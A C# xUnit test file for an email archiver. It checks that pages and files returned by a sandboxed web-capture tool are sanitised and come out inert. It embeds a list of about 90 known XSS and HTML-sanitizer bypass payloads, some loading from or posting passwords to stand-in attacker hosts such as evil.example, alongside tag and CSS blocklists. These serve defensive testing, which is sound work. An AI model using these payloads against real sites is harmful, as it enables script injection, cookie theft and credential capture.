using System.Text;
using System.Text.RegularExpressions;
using AngleSharp.Html.Parser;
using MailArch.Core.Web;
using MimeKit;
using Xunit;

namespace MailArch.Tests;

/// <summary>
/// What comes back from the sandbox is treated as hostile. These tests play the part of a
/// capture tool that has been taken over, and check nothing unwanted gets into the archive.
/// </summary>
public sealed partial class WebImportTests : IDisposable
{
    private readonly string _out = Path.Combine(Path.GetTempPath(), "mailarch-out-" + Guid.NewGuid().ToString("N"));
    private static readonly byte[] Png = TestImages.Png(40, 20);
    private static byte[] Jpeg => File.ReadAllBytes(Path.Combine(AppContext.BaseDirectory, "Assets", "photo-large.jpg"));

    public WebImportTests() => Directory.CreateDirectory(_out);

    public void Dispose()
    {
        try { Directory.Delete(_out, true); } catch { }
    }

    private static readonly List<CaptureItem> Job =
    [
        new(1, 101, "https://cdn.shop.example/logo.png", WebKind.Image),
        new(2, 102, "https://shop.example/blog/1", WebKind.Page),
    ];

    private void Put(string name, byte[] data) => File.WriteAllBytes(Path.Combine(_out, name), data);
    private void Put(string name, string text) => Put(name, Encoding.UTF8.GetBytes(text));
    private void Meta(int n, string json) => Put($"{n}.meta", json);

    private void GoodResults()
    {
        Meta(1, """{"ok":true,"status":200,"type":"image/png"}""");
        Put("1.body", Png);
        Meta(2, """{"ok":true,"status":200,"type":"multipart/related","title":"A post","finalUrl":"https://shop.example/blog/1?ref=x"}""");
        Put("2.body", Mhtml("""<html><head><title>Post</title><link rel=stylesheet href="site.css"></head><body><h1>Hello</h1><img src="pic.png"><a href="/blog/2">Next</a><script>alert(1)</script></body></html>"""));
        Put("2.shot", Jpeg[..Math.Min(Jpeg.Length, 2_000_000)]);
    }

    /// <summary>A page saved the way a browser saves one (multipart/related).</summary>
    internal static byte[] Mhtml(string html, string? css = ".x{background:url(pic.png)}", byte[]? pic = null)
    {
        var related = new Multipart("related");
        related.Add(new TextPart("html") { Text = html, ContentLocation = new Uri("https://shop.example/blog/1") });
        if (css != null) related.Add(new TextPart("css") { Text = css, ContentLocation = new Uri("https://shop.example/blog/site.css") });
        related.Add(new MimePart("image", "png") { Content = new MimeContent(new MemoryStream(pic ?? Png)), ContentLocation = new Uri("https://shop.example/blog/pic.png"), ContentTransferEncoding = ContentEncoding.Base64 });
        var m = new MimeMessage { Subject = "page", Body = related };
        m.From.Add(new MailboxAddress("", "saved@by.browser"));
        return TestMail.Bytes(m);
    }

    [Fact]
    public void Good_results_are_kept_and_pages_come_out_inert()
    {
        GoodResults();
        Put("done.json", """{"connection":"tor","torConnected":true,"homeNetworkBlocked":true,"directBlocked":true,"checks":["Tor: ok"]}""");
        var r = WebImport.Import(_out, Job);

        Assert.Empty(r.Rejected);
        Assert.Empty(r.Missing);
        Assert.True(r.Done!.TorConnected);
        var img = r.Items.Single(i => i.Item.N == 1);
        Assert.True(img.Ok);
        Assert.Equal(Png, img.Content);
        Assert.Equal("image/png", img.ContentType);

        var page = r.Items.Single(i => i.Item.N == 2);
        Assert.True(page.Ok, page.Error);
        Assert.Equal("A post", page.Title);
        Assert.Equal("https://shop.example/blog/1?ref=x", page.FinalUrl);
        Assert.NotNull(page.Shot);
        var html = Encoding.UTF8.GetString(page.Content!);
        Assert.Contains("<h1>Hello</h1>", html);
        Assert.Contains("href=\"https://shop.example/blog/2\"", html);
        Assert.Contains("data:image/png;base64,", html);
        Assert.DoesNotContain("alert", html);
        AssertInert(html);
    }

    [Fact]
    public void Unexpected_files_folders_and_links_are_refused()
    {
        GoodResults();
        Directory.CreateDirectory(Path.Combine(_out, "3.body"));
        Put("notes.txt", "hi");
        Put("1.meta.bak", "x");
        Put("01.exe", "MZ");
        Put("9.meta", """{"ok":true}""");    // not asked for
        Put("1.shot", Png);                    // pictures have no page picture
        var r = WebImport.Import(_out, Job);
        Assert.Contains(r.Rejected, x => x.StartsWith("3.body: folder"));
        Assert.Contains(r.Rejected, x => x.StartsWith("notes.txt"));
        Assert.Contains(r.Rejected, x => x.StartsWith("1.meta.bak"));
        Assert.Contains(r.Rejected, x => x.StartsWith("01.exe"));
        Assert.Contains(r.Rejected, x => x.StartsWith("9.meta"));
        Assert.Contains(r.Rejected, x => x.StartsWith("1.shot"));
        Assert.True(r.Items.All(i => i.Ok));
    }

    [Fact]
    public void A_link_in_place_of_a_result_is_never_followed()
    {
        Meta(1, """{"ok":true,"type":"image/png"}""");
        var secret = Path.Combine(Path.GetTempPath(), "mailarch-secret-" + Guid.NewGuid().ToString("N") + ".png");
        File.WriteAllBytes(secret, Png); // a real picture the sandbox should never be able to hand us
        try
        {
            File.CreateSymbolicLink(Path.Combine(_out, "1.body"), secret);
            var r = WebImport.Import(_out, Job);
            Assert.Contains(r.Rejected, x => x.StartsWith("1.body: link"));
            Assert.False(r.Items.Single(i => i.Item.N == 1).Ok);

            WebImport.Clear(_out);
            Assert.True(File.Exists(secret)); // clearing removes the link, not what it points to
            Assert.Empty(Directory.EnumerateFileSystemEntries(_out));
        }
        finally { File.Delete(secret); }
    }

    [Fact]
    public void Oversized_files_are_refused_without_being_read()
    {
        Meta(1, """{"ok":true,"type":"image/png"}""");
        using (var f = File.Create(Path.Combine(_out, "1.body"))) f.SetLength(6L * 1024 * 1024); // sparse: costs nothing
        Meta(2, "{\"ok\":true,\"title\":\"" + new string('a', 20_000) + "\"}");
        var r = WebImport.Import(_out, Job);
        Assert.Contains(r.Rejected, x => x.StartsWith("1.body: too big"));
        Assert.Contains(r.Rejected, x => x.StartsWith("2.meta: too big"));
        Assert.All(r.Items, i => Assert.False(i.Ok));
    }

    [Fact]
    public void The_tools_log_is_kept_as_plain_text_only()
    {
        GoodResults();
        Put("log.txt", "[00:01] netsh ok\r\n\u001b[31mred\u0007 \u202Eevil\n");
        var r = WebImport.Import(_out, Job);
        Assert.Empty(r.Rejected);
        Assert.Equal("[00:01] netsh ok\n?[31mred? ?evil\n", r.Log);
        using (var f = File.Create(Path.Combine(_out, "log.txt"))) f.SetLength(2L * 1024 * 1024);
        Assert.Equal("(the log was too big to read)", WebImport.Import(_out, Job).Log);
    }

    [Fact]
    public void A_flood_of_files_is_not_read()
    {
        for (var i = 0; i < 500; i++) Put($"junk{i}", "x");
        var r = WebImport.Import(_out, Job);
        Assert.Contains("too many files; the rest were not looked at", r.Rejected);
        Assert.True(r.Rejected.Count < 100);
    }

    [Theory]
    [InlineData("not json")]
    [InlineData("")]
    [InlineData("""{"ok":true,"evil":1}""")]
    [InlineData("""{"ok":"yes"}""")]
    [InlineData("""{"ok":true,"title":{"a":{"b":{"c":{"d":{"e":{"f":{"g":1}}}}}}}}""")]
    [InlineData("""[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[[]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]]""")]
    [InlineData("""{"ok":true,"status":99999999999999999999}""")]
    public void Malformed_reports_are_refused(string meta)
    {
        Meta(1, meta);
        Put("1.body", Png);
        var r = WebImport.Import(_out, Job);
        Assert.False(r.Items.Single(i => i.Item.N == 1).Ok);
    }

    [Theory]
    [InlineData("<svg xmlns='http://www.w3.org/2000/svg' onload='alert(1)'/>")]
    [InlineData("<html><script>alert(1)</script></html>")]
    [InlineData("MZ\u0090\u0000 this is a program")]
    [InlineData("GIF89a")]
    public void Pictures_that_are_not_pictures_are_refused(string body)
    {
        Meta(1, """{"ok":true,"type":"image/png"}""");
        Put("1.body", body);
        var r = WebImport.Import(_out, Job);
        var item = r.Items.Single(i => i.Item.N == 1);
        Assert.False(item.Ok);
        Assert.True(item.Permanent);
    }

    [Fact]
    public void Image_bombs_are_refused_from_the_header_alone()
    {
        Meta(1, """{"ok":true,"type":"image/png"}""");
        Put("1.body", TestImages.Png(60_000, 60_000));
        Assert.False(WebImport.Import(_out, Job).Items.Single(i => i.Item.N == 1).Ok);
    }

    [Fact]
    public void The_tools_words_are_cleaned_and_its_addresses_are_not_trusted()
    {
        GoodResults();
        Meta(2, """{"ok":true,"title":"Hi\u0007\u202Egnp.exe\r\nthere","finalUrl":"javascript:alert(1)"}""");
        Put("done.json", """{"connection":"tor","error":"bad\u0000\u001b[31mthing","checks":["\u202Eevil"]}""");
        var r = WebImport.Import(_out, Job);
        var page = r.Items.Single(i => i.Item.N == 2);
        Assert.Equal("Hi gnp.exe there", page.Title);
        Assert.Null(page.FinalUrl);
        Assert.Equal("https://shop.example/blog/1", page.Item.Url); // always our own address
        Assert.Equal("bad [31mthing", r.Done!.Error);
        Assert.Equal(["evil"], r.Done.Checks!);
    }

    [Fact]
    public void A_page_picture_that_is_not_a_photo_is_dropped_but_the_page_kept()
    {
        GoodResults();
        Put("2.shot", "<svg onload=alert(1)>");
        var page = WebImport.Import(_out, Job).Items.Single(i => i.Item.N == 2);
        Assert.True(page.Ok);
        Assert.Null(page.Shot);
    }

    [Fact]
    public void Missing_results_leave_the_item_in_the_queue_and_failures_are_passed_on()
    {
        Meta(2, """{"ok":false,"status":404,"permanent":true,"error":"Not found"}""");
        var r = WebImport.Import(_out, Job);
        Assert.Equal([1], r.Missing.Select(m => m.N));
        var p = r.Items.Single();
        Assert.False(p.Ok);
        Assert.True(p.Permanent);
        Assert.Equal("Not found", p.Error);
    }

    [Fact]
    public void A_missing_results_folder_or_a_link_to_one_is_refused()
    {
        Assert.Equal(2, WebImport.Import(Path.Combine(_out, "nope"), Job).Missing.Count);
        var link = _out + "-link";
        Directory.CreateSymbolicLink(link, _out);
        try
        {
            GoodResults();
            var r = WebImport.Import(link, Job);
            Assert.Equal(2, r.Missing.Count);
            Assert.Empty(r.Items);
        }
        finally { Directory.Delete(link); }
    }

    [Fact]
    public void Progress_is_read_only_when_small_and_well_formed()
    {
        Put("progress.json", """{"done":5,"total":3,"stage":"Saving\u0007 pages"}""");
        var p = WebImport.ReadProgress(_out)!;
        Assert.Equal(3, p.Done);
        Assert.Equal("Saving pages", p.Stage);
        Put("progress.json", new string(' ', 5000));
        Assert.Null(WebImport.ReadProgress(_out));
        Put("progress.json", "{");
        Assert.Null(WebImport.ReadProgress(_out));
    }

    // ---------------- Pages ----------------

    /// <summary>Ways people have got script or network access past HTML cleaners (OWASP and others).</summary>
    public static readonly string[] Attacks =
    [
        "<script>alert(1)</script>",
        "<SCRIPT SRC=https://evil.example/x.js></SCRIPT>",
        "<IMG SRC=\"javascript:alert('XSS');\">",
        "<IMG SRC=JaVaScRiPt:alert('XSS')>",
        "<IMG SRC=`javascript:alert(\"RSnake says, 'XSS'\")`>",
        "<a onmouseover=\"alert(document.cookie)\">xxs link</a>",
        "<IMG \"\"\"><SCRIPT>alert(\"XSS\")</SCRIPT>\"\\>",
        "<IMG SRC=# onmouseover=\"alert('xxs')\">",
        "<IMG SRC=/ onerror=\"alert(String.fromCharCode(88,83,83))\"></img>",
        "<img src=x onerror=\"&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000039&#0000088&#0000083&#0000083&#0000039&#0000041\">",
        "<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;>",
        "<IMG SRC=\"jav\tascript:alert('XSS');\">",
        "<IMG SRC=\"jav&#x0A;ascript:alert('XSS');\">",
        "<IMG SRC=\" &#14;  javascript:alert('XSS');\">",
        "<SCRIPT/XSS SRC=\"http://xss.rocks/xss.js\"></SCRIPT>",
        "<BODY onload!#$%&()*~+-_.,:;?@[/|\\]^`=alert(\"XSS\")>",
        "<<SCRIPT>alert(\"XSS\");//\\<</SCRIPT>",
        "<SCRIPT SRC=http://xss.rocks/xss.js?< B >",
        "<IMG SRC=\"`<javascript:alert>`('XSS')\"",
        "</TITLE><SCRIPT>alert(\"XSS\");</SCRIPT>",
        "<INPUT TYPE=\"IMAGE\" SRC=\"javascript:alert('XSS');\">",
        "<BODY BACKGROUND=\"javascript:alert('XSS')\">",
        "<IMG DYNSRC=\"javascript:alert('XSS')\">",
        "<IMG LOWSRC=\"javascript:alert('XSS')\">",
        "<STYLE>li {list-style-image: url(\"javascript:alert('XSS')\");}</STYLE><UL><LI>XSS</br>",
        "<svg/onload=alert('XSS')>",
        "<BR SIZE=\"&{alert('XSS')}\">",
        "<LINK REL=\"stylesheet\" HREF=\"javascript:alert('XSS');\">",
        "<LINK REL=\"stylesheet\" HREF=\"http://xss.rocks/xss.css\">",
        "<STYLE>@import'http://xss.rocks/xss.css';</STYLE>",
        "<STYLE>@im\\port'\\ja\\vasc\\ript:alert(\"XSS\")';</STYLE>",
        "<META HTTP-EQUIV=\"Link\" Content=\"<http://xss.rocks/xss.css>; REL=stylesheet\">",
        "<STYLE>BODY{-moz-binding:url(\"http://xss.rocks/xssmoz.xml#xss\")}</STYLE>",
        "<IMG STYLE=\"xss:expr/*XSS*/ession(alert('XSS'))\">",
        "<STYLE TYPE=\"text/javascript\">alert('XSS');</STYLE>",
        "<STYLE>.XSS{background-image:url(\"javascript:alert('XSS')\");}</STYLE><A CLASS=XSS></A>",
        "<STYLE type=\"text/css\">BODY{background:url(\"javascript:alert('XSS')\")}</STYLE>",
        "<div style=\"background:u\\72l(https://evil.example/x.png)\">escaped url</div>",
        "<div style=\"background:url(&quot;https://evil.example/x.png&quot;)\">entity url</div>",
        "<div style=\"background-image:image-set('https://evil.example/a.png' 1x)\">set</div>",
        "<div style=\"--u:url(https://evil.example/v.png);background:var(--u)\">var</div>",
        "<META HTTP-EQUIV=\"refresh\" CONTENT=\"0;url=javascript:alert('XSS');\">",
        "<META HTTP-EQUIV=\"refresh\" CONTENT=\"0;url=https://evil.example/\">",
        "<IFRAME SRC=\"javascript:alert('XSS');\"></IFRAME>",
        "<IFRAME SRC=# onmouseover=\"alert(document.cookie)\"></IFRAME>",
        "<iframe srcdoc=\"<script>alert(1)</script>\"></iframe>",
        "<FRAMESET><FRAME SRC=\"javascript:alert('XSS');\"></FRAMESET>",
        "<TABLE BACKGROUND=\"javascript:alert('XSS')\">",
        "<TABLE><TD BACKGROUND=\"javascript:alert('XSS')\">",
        "<DIV STYLE=\"background-image: url(javascript:alert('XSS'))\">",
        "<DIV STYLE=\"background-image:\\0075\\0072\\006C\\0028'\\006a\\0061\\0076\\0061\\0073\\0063\\0072\\0069\\0070\\0074\\003a\\0061\\006c\\0065\\0072\\0074\\0028.1027\\0058.1053\\0053\\0027\\0029'\\0029\">",
        "<DIV STYLE=\"width: expression(alert('XSS'));\">",
        "<BASE HREF=\"javascript:alert('XSS');//\">",
        "<base href=\"https://evil.example/\"><img src=\"x.png\">",
        "<OBJECT TYPE=\"text/x-scriptlet\" DATA=\"http://xss.rocks/scriptlet.html\"></OBJECT>",
        "<EMBED SRC=\"data:image/svg+xml;base64,PHN2ZyB4bWxuczpzdmc9Imh0dH A6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiB4bWxucz0iaHR0cDovL3d3dy53My5vcmcv MjAwMC9zdmciIHhtbG5zOnhsaW5rPSJodHRwOi8vd3d3LnczLm9yZy8xOTk5L3hs aW5rIiB2ZXJzaW9uPSIxLjAiIHg9IjAiIHk9IjAiIHdpZHRoPSIxOTQiIGhlaWdodD0iMjAw IiBpZD0ieHNzIj48c2NyaXB0IHR5cGU9InRleHQvZWNtYXNjcmlwdCI+YWxlcnQoIlh TUyIpOzwvc2NyaXB0Pjwvc3ZnPg==\" type=\"image/svg+xml\" AllowScriptAccess=\"always\"></EMBED>",
        "<img src=\"data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+\">",
        "<img src=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">",
        "<a href=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">data link</a>",
        "<a href=\"javascript:alert(1)\">js link</a>",
        "<a href=\" javascript:alert(1)\">spaced js link</a>",
        "<a href=\"vbscript:msgbox(1)\">vb link</a>",
        "<a href=\"file:///C:/Windows/win.ini\">file</a>",
        "<a href=\"https://user:pw@evil.example/\">creds</a>",
        "<a href=\"https://ok.example/\" ping=\"https://evil.example/ping\" target=\"_blank\">ping</a>",
        "<form action=\"https://evil.example/steal\"><input name=p type=password><button formaction=\"https://evil.example/2\">Go</button></form>",
        "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>",
        "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\">",
        "<svg><foreignObject><img src=x onerror=alert(1)></foreignObject></svg>",
        "<template><img src=x onerror=alert(1)></template>",
        "<video poster=\"https://evil.example/p.jpg\"><source src=\"https://evil.example/v.mp4\"></video>",
        "<audio src=\"https://evil.example/a.mp3\" autoplay></audio>",
        "<img srcset=\"https://evil.example/a.png 1x, https://evil.example/b.png 2x\">",
        "<picture><source srcset=\"https://evil.example/a.webp\"><img src=\"https://evil.example/b.png\"></picture>",
        "<link rel=\"prefetch\" href=\"https://evil.example/\"><link rel=\"dns-prefetch\" href=\"//evil.example\">",
        "<div style=\"background:url(//evil.example/protocol-relative.png)\">pr</div>",
        "<img src=\"https://evil.example/remote.png\">",
        "<table background=\"https://evil.example/bg.png\"><tr><td>t</td></tr></table>",
        "<object data=\"https://evil.example/x.swf\"></object>",
        "<applet code=\"x.class\"></applet>",
        "<isindex action=\"javascript:alert(1)\">",
        "<xss id=x tabindex=1 onfocus=alert(1)></xss>",
        "<details open ontoggle=alert(1)>",
        "<marquee onstart=alert(1)>",
        "<body onpageshow=alert(1)>",
        "<a href=\"#\" xlink:href=\"javascript:alert(1)\">x</a>",
        "<div data-x=\"1\" is=\"evil-element\" nonce=\"abc\">attrs</div>",
        "<p>Safe text with <b>bold</b> &amp; <i>italics</i>.</p>",
    ];

    [Fact]
    public void Every_known_attack_comes_out_inert()
    {
        foreach (var attack in Attacks)
        {
            var html = $"<html><head><title>t</title></head><body>{attack}</body></html>";
            var fromHtml = PageCleaner.FromHtml(Encoding.UTF8.GetBytes(html), "https://shop.example/blog/1")!;
            AssertInert(fromHtml.Html, attack);
            var fromMhtml = PageCleaner.FromMhtml(Mhtml(html), "https://shop.example/blog/1")!;
            AssertInert(fromMhtml.Html, attack);
        }
    }

    [Fact]
    public void Stylesheets_and_pictures_from_the_saved_page_are_embedded_only_when_proven()
    {
        var html = """
            <html><head><link rel=stylesheet href="site.css"><style>@font-face{font-family:F;src:url(font.woff2) format('woff2')}</style></head>
            <body><img src="pic.png"><img src="https://shop.example/blog/fake.png"><div style="background:url('pic.png')">bg</div></body></html>
            """;
        var related = new Multipart("related")
        {
            new TextPart("html") { Text = html, ContentLocation = new Uri("https://shop.example/blog/1") },
            new TextPart("css") { Text = ".a{color:red;background:url(pic.png)} @import 'other.css';", ContentLocation = new Uri("https://shop.example/blog/site.css") },
            new MimePart("image", "png") { Content = new MimeContent(new MemoryStream(Png)), ContentLocation = new Uri("https://shop.example/blog/pic.png"), ContentTransferEncoding = ContentEncoding.Base64 },
            new MimePart("image", "png") { Content = new MimeContent(new MemoryStream("<svg onload=alert(1)>"u8.ToArray())), ContentLocation = new Uri("https://shop.example/blog/fake.png"), ContentTransferEncoding = ContentEncoding.Base64 },
            new MimePart("font", "woff2") { Content = new MimeContent(new MemoryStream([.. "wOF2"u8.ToArray(), .. new byte[40]])), ContentLocation = new Uri("https://shop.example/blog/font.woff2"), ContentTransferEncoding = ContentEncoding.Base64 },
        };
        var r = PageCleaner.FromMhtml(TestMail.Bytes(new MimeMessage { Body = related }), "https://shop.example/blog/1")!;
        AssertInert(r.Html);
        Assert.Contains("color: rgba(255, 0, 0, 1)", r.Html);
        Assert.Equal(3, Regex.Matches(r.Html, "data:image/png;base64,").Count);
        Assert.Contains("data:font/woff2;base64,", r.Html);
        Assert.Equal(2, r.Images);  // the picture (used four times, read once) and the font
        Assert.Equal(1, r.Dropped); // the fake picture
        Assert.DoesNotContain("PHN2Zy", r.Html); // the SVG, in base64
    }

    [Fact]
    public void Random_mixes_of_attack_pieces_always_come_out_inert()
    {
        string[] pieces =
        [
            "<", ">", "</", "\"", "'", "=", " ", "/", "script", "img", "svg", "style", "iframe", "a", "src", "href", "onerror", "onload",
            "javascript:", "data:text/html,", "data:image/svg+xml;base64,PHN2Zz4=", "url(", ")", "https://evil.example/x", "//evil.example",
            "&#106;", "&#x3A;", "\\", "\\75", "expression(", "@import", "<!--", "-->", "<![CDATA[", "]]>", "\t", "\n", "\0", "`",
            "background", "style=", "srcset", "base", "meta", "http-equiv=refresh", "content=0;url=", "{", "}", ";", ":",
        ];
        var rnd = new Random(12345);
        for (var i = 0; i < 1500; i++)
        {
            var sb = new StringBuilder("<html><body>");
            for (var k = rnd.Next(5, 60); k > 0; k--) sb.Append(pieces[rnd.Next(pieces.Length)]);
            var html = sb.Append("</body></html>").ToString();
            var r = PageCleaner.FromHtml(Encoding.UTF8.GetBytes(html), "https://shop.example/");
            Assert.NotNull(r);
            AssertInert(r.Html, html);
        }
    }

    [Fact]
    public void Broken_page_files_are_refused_not_crashed_on()
    {
        Assert.Null(PageCleaner.FromMhtml([], "https://shop.example/"));
        Assert.Null(PageCleaner.FromMhtml("Content-Type: image/png\r\n\r\nxx"u8.ToArray(), "https://shop.example/"));
        var rnd = new Random(7);
        var good = Mhtml("<p>hello</p>");
        for (var i = 0; i < 300; i++)
        {
            var bad = (byte[])good.Clone();
            for (var k = 0; k < 20; k++) bad[rnd.Next(bad.Length)] = (byte)rnd.Next(256);
            var r = PageCleaner.FromMhtml(bad, "https://shop.example/");
            if (r != null) AssertInert(r.Html);
        }
    }

    /// <summary>
    /// The real test: every cleaned attack page is opened in Chromium with scripts switched on and
    /// the page's own security policy taken out. Nothing may load, run, pop up or navigate.
    /// Runs where Node and Playwright are installed (developer machines, this repository's CI).
    /// </summary>
    [Fact]
    public void In_a_real_browser_cleaned_pages_load_nothing_and_run_nothing()
    {
        var script = Path.Combine(AppContext.BaseDirectory, "BrowserCheck", "check.js");
        var dir = Path.Combine(_out, "pages");
        Directory.CreateDirectory(dir);
        var i = 0;
        foreach (var attack in Attacks)
        {
            var html = $"<html><head><title>t</title></head><body>{attack}<p>after</p></body></html>";
            File.WriteAllText(Path.Combine(dir, $"{i++:000}-html.html"), PageCleaner.FromHtml(Encoding.UTF8.GetBytes(html), "https://shop.example/")!.Html);
            File.WriteAllText(Path.Combine(dir, $"{i++:000}-mhtml.html"), PageCleaner.FromMhtml(Mhtml(html), "https://shop.example/blog/1")!.Html);
        }
        // A control page that is NOT cleaned, to prove the check itself notices things.
        File.WriteAllText(Path.Combine(dir, "zzz-control.html"), "<img src=https://evil.example/x.png><script>alert(1)</script>");

        string output;
        try
        {
            var psi = new System.Diagnostics.ProcessStartInfo("node", [script, dir]) { RedirectStandardOutput = true, RedirectStandardError = true };
            psi.Environment["NODE_PATH"] = Environment.GetEnvironmentVariable("NODE_PATH") ?? "";
            using var p = System.Diagnostics.Process.Start(psi)!;
            output = p.StandardOutput.ReadToEnd();
            p.WaitForExit(300_000);
        }
        catch (System.ComponentModel.Win32Exception) { output = ""; } // no Node here
        if (string.IsNullOrWhiteSpace(output) || output.Contains("Cannot find module 'playwright'") || output.Contains("Executable doesn't exist"))
        {
            Assert.True(Environment.GetEnvironmentVariable("MAILARCH_REQUIRE_BROWSER") != "1", "a browser is required for this check: " + output);
            return;
        }

        using var json = System.Text.Json.JsonDocument.Parse(output);
        Assert.Equal(i + 1, json.RootElement.GetProperty("pages").GetInt32());
        var failures = json.RootElement.GetProperty("failures").EnumerateArray().ToList();
        var control = Assert.Single(failures, f => f.GetProperty("file").GetString() == "zzz-control.html");
        Assert.Contains(control.GetProperty("problems").EnumerateArray(), p => p.GetString()!.StartsWith("request: https://evil.example/"));
        Assert.Contains(control.GetProperty("problems").EnumerateArray(), p => p.GetString()!.StartsWith("dialog:"));
        Assert.True(failures.Count == 1, string.Join("\n", failures.Select(f => f.ToString())));
    }

    /// <summary>
    /// What "inert" means: nothing that can run, nothing that can load from anywhere, and links
    /// only to web addresses. Checked by parsing the output the way a browser would.
    /// </summary>
    internal static void AssertInert(string html, string? source = null)
    {
        var why = source != null ? $"\nfrom: {source}\nout: {html}" : $"\nout: {html}";
        var doc = new HtmlParser().ParseDocument(html);
        string[] forbidden = ["script", "iframe", "frame", "frameset", "object", "embed", "applet", "base", "form", "input", "button",
            "textarea", "svg", "math", "link", "video", "audio", "source", "template", "noscript", "portal"];
        foreach (var el in doc.All)
        {
            Assert.False(forbidden.Contains(el.LocalName), $"<{el.LocalName}> kept{why}");
            if (el.LocalName == "meta")
            {
                var eq = el.GetAttribute("http-equiv");
                Assert.True(eq == null && el.HasAttribute("charset") || eq == "Content-Security-Policy" && el.GetAttribute("content") == PageCleaner.ContentSecurityPolicy, $"meta kept{why}");
            }
            foreach (var a in el.Attributes)
            {
                var n = a.Name.ToLowerInvariant();
                Assert.False(n.StartsWith("on"), $"{n} kept{why}");
                Assert.False(n is "srcset" or "srcdoc" or "action" or "formaction" or "ping" or "poster" or "dynsrc" or "lowsrc" or "data" or "xlink:href" or "target", $"{n} kept{why}");
                if (n is "src" or "background")
                    Assert.Matches(SafeData(), a.Value);
                if (n == "href")
                {
                    Assert.Equal("a", el.LocalName is "a" or "area" ? "a" : el.LocalName);
                    Assert.Matches("^https?://[^@/]+(/|$)", a.Value);
                }
                if (n == "style") AssertCssInert(a.Value, why);
                Assert.DoesNotContain("javascript:", a.Value, StringComparison.OrdinalIgnoreCase);
            }
        }
        foreach (var style in doc.QuerySelectorAll("style")) AssertCssInert(style.TextContent, why);
    }

    private static void AssertCssInert(string css, string why)
    {
        foreach (Match m in Regex.Matches(css, @"url\(\s*['""]?([^'"")]*)", RegexOptions.IgnoreCase))
            Assert.Matches(SafeData(), m.Groups[1].Value);
        Assert.DoesNotMatch(new Regex(@"@import|expression\s*\(|-moz-binding|behavior\s*:|javascript:|image-set|\\", RegexOptions.IgnoreCase), css.Replace("\\\"", ""));
    }

    [GeneratedRegex(@"^data:(image/(png|jpeg|gif|webp)|font/(woff2?|ttf|otf));base64,[A-Za-z0-9+/=]+$")]
    private static partial Regex SafeData();
}
